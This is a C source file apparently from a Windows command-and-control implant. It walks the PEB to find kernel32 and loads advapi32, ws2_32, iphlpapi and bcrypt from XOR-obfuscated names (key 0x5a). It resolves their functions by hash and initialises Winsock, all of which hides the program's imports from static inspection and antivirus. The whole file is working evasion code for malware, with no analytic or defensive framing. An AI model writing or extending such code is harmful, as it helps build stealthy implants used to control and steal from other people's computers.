/*
 * api.c — resolve kernel32 and optional Windows module entry points from the
 * PEB and PE export tables.
 */

#define WIN32_LEAN_AND_MEAN

#include "api.h"

#include "ndll.h"

#include <stdatomic.h>
#include <stddef.h>

c2_win_api c2_wa;

static const uint8_t advapi32_name[] = {0x3b, 0x3e, 0x2c, 0x3b, 0x2a, 0x33,
                                        0x69, 0x68, 0x74, 0x3e, 0x36, 0x36};
static const uint8_t ws2_32_name[] = {0x2d, 0x29, 0x68, 0x05, 0x69,
                                      0x68, 0x74, 0x3e, 0x36, 0x36};
static const uint8_t iphlpapi_name[] = {0x33, 0x2a, 0x32, 0x36, 0x2a, 0x3b,
                                        0x2a, 0x33, 0x74, 0x3e, 0x36, 0x36};
static const uint8_t bcrypt_name[] = {0x38, 0x39, 0x28, 0x23, 0x2a,
                                      0x2e, 0x74, 0x3e, 0x36, 0x36};

static void *sym(void *base, uint32_t hash) {
  return c2_win_module_symbol_hash(base, hash, 0);
}

#define C2_API_RESOLVE(name, field, hash)                                      \
  do {                                                                         \
    c2_wa.field = sym(base, hash);                                             \
    if (c2_wa.field == NULL)                                                   \
      return -1;                                                               \
  } while (0);

static int resolve_kernel32(void *base) {
  C2_KERNEL32_APIS(C2_API_RESOLVE);
  return 0;
}

static int resolve_advapi32(void *base) {
  C2_ADVAPI32_APIS(C2_API_RESOLVE);
  return 0;
}

static int resolve_iphlpapi(void *base) {
  C2_IPHLPAPI_APIS(C2_API_RESOLVE);
  return 0;
}

static int resolve_ws2_32(void *base) {
  C2_WS2_32_APIS(C2_API_RESOLVE);
  return 0;
}

static int resolve_bcrypt(void *base) {
  C2_BCRYPT_APIS(C2_API_RESOLVE);
  return 0;
}

#undef C2_API_RESOLVE

NTSTATUS c2_win_bcrypt_gen_random(void *algorithm, unsigned char *buf,
                                  unsigned long len, unsigned long flags) {
  if (c2_wa.bcrypt_gen_random == NULL)
    return -1;
  return c2_wa.bcrypt_gen_random(algorithm, buf, len, flags);
}

static atomic_flag init_lock = ATOMIC_FLAG_INIT;
static atomic_int initialized;

int c2_win_api_init(void) {
  if (atomic_load_explicit(&initialized, memory_order_acquire))
    return 0;
  while (atomic_flag_test_and_set_explicit(&init_lock, memory_order_acquire))
    ;
  if (atomic_load_explicit(&initialized, memory_order_relaxed)) {
    atomic_flag_clear_explicit(&init_lock, memory_order_release);
    return 0;
  }

  void *kernel32 = c2_win_module_find_hash(C2_HASH_MOD_KERNEL32);
  void *advapi = c2_win_module_load_xor(C2_HASH_MOD_ADVAPI32, advapi32_name,
                                        sizeof(advapi32_name), 0x5a);
  void *ws2 = c2_win_module_load_xor(C2_HASH_MOD_WS2_32, ws2_32_name,
                                     sizeof(ws2_32_name), 0x5a);
  void *iphlp = c2_win_module_load_xor(C2_HASH_MOD_IPHLPAPI, iphlpapi_name,
                                       sizeof(iphlpapi_name), 0x5a);
  void *bcrypt = c2_win_module_load_xor(C2_HASH_MOD_BCRYPT, bcrypt_name,
                                        sizeof(bcrypt_name), 0x5a);
  int ok = kernel32 != NULL && advapi != NULL && ws2 != NULL && iphlp != NULL &&
           bcrypt != NULL;
  if (ok)
    ok = resolve_kernel32(kernel32) == 0 && resolve_advapi32(advapi) == 0 &&
         resolve_iphlpapi(iphlp) == 0 && resolve_ws2_32(ws2) == 0 &&
         resolve_bcrypt(bcrypt) == 0;
  if (ok) {
    WSADATA data;
    ok = c2_wa.wsa_startup(MAKEWORD(2, 2), &data) == 0;
  }

  if (ok)
    atomic_store_explicit(&initialized, 1, memory_order_release);
  atomic_flag_clear_explicit(&init_lock, memory_order_release);
  return ok ? 0 : -1;
}
